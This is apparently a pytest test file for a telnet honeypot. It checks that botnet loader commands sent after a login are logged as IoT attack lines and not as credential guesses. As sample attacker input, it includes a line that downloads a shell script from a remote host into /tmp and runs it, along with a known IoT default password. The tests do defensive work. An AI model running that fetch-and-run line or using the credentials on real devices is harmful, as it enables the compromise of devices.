"""A loader's first words at a retry prompt are not another login (hp_telnet).

Measured 2026-12-03: 5,069 retry rows in three days held `enable`/`system`/`shell`/`sh` in the
username and password fields, unlabelled, and the line that follows them was never read.
"""

from __future__ import annotations

import asyncio

import pytest

import honeylens.honeypots.hp_telnet as telnet

PEER = ("203.0.113.9", 40123)


class Writer:
    def __init__(self):
        self.sent = bytearray()

    def write(self, data: bytes) -> None:
        self.sent.extend(data)

    async def drain(self) -> None:
        pass


@pytest.fixture
def session(monkeypatch):
    events: list[dict] = []

    def fake_log_event(protocol, peer, event, attack_type=None, severity=None, **kw):
        events.append({**event, "_attack_type": attack_type})

    monkeypatch.setattr(telnet, "log_event", fake_log_event)

    def run(*lines: str) -> tuple[bytes, list[dict]]:
        hp = telnet.TelnetHoneypot()
        writer = Writer()

        async def go() -> None:
            reader = asyncio.StreamReader()
            reader.feed_data("".join(line + "\r\n" for line in lines).encode())
            reader.feed_eof()
            await hp.handle_connection(reader, writer, PEER)

        asyncio.run(go())
        return bytes(writer.sent), events

    return run


def test_three_honest_guesses_are_three_credential_rows(session):
    _, events = session("root", "root", "admin", "admin", "guest", "12345")
    assert [e["phase"] for e in events] == ["auth", "auth_retry", "auth_retry"]
    assert {e["_attack_type"] for e in events} == {"CREDENTIAL_CAPTURE"}


def test_loader_words_after_a_login_are_loader_lines_and_the_download_line_is_kept(session):
    download = "cd /tmp; wget http://198.51.100.7/bins.sh; sh bins.sh"
    sent, events = session(
        "root", "xc3511", "enable", "system", "shell", "sh", "/bin/busybox KDVR", download
    )
    assert events[0]["phase"] == "auth" and events[0]["_attack_type"] == "CREDENTIAL_CAPTURE"
    loader = events[1:]
    assert [e["line"] for e in loader] == [
        "enable", "system", "shell", "sh", "/bin/busybox KDVR", download,
    ]  # fmt: skip
    assert {e["phase"] for e in loader} == {"loader"}
    assert {e["_attack_type"] for e in loader} == {"IOT_ATTACK"}
    assert {e["rule"] for e in loader} == {"telnet_loader_preamble"}
    assert [e["loader_word"] for e in loader] == [True, True, True, True, True, False]
    assert b"KDVR: applet not found" in sent
    assert all("password" not in e for e in loader)


def test_a_loader_word_as_the_first_account_name_is_still_a_login(session):
    # `shell` and `system` are real default accounts; the first prompt is a login prompt.
    _, events = session("shell", "sh")
    assert events[0]["phase"] == "auth" and events[0]["username"] == "shell"


def test_the_loader_capture_is_capped(session):
    _, events = session("root", "root", "enable", *[f"echo {i}" for i in range(50)])
    assert len([e for e in events if e["phase"] == "loader"]) == telnet.LOADER_MAX_LINES


def test_a_real_applet_is_not_answered_as_unknown():
    assert telnet.loader_reply("/bin/busybox wget") == b"# "
    assert telnet.loader_reply("/bin/busybox ECCHI") == b"ECCHI: applet not found\r\n# "
    assert telnet.loader_reply("enable") == b"# "
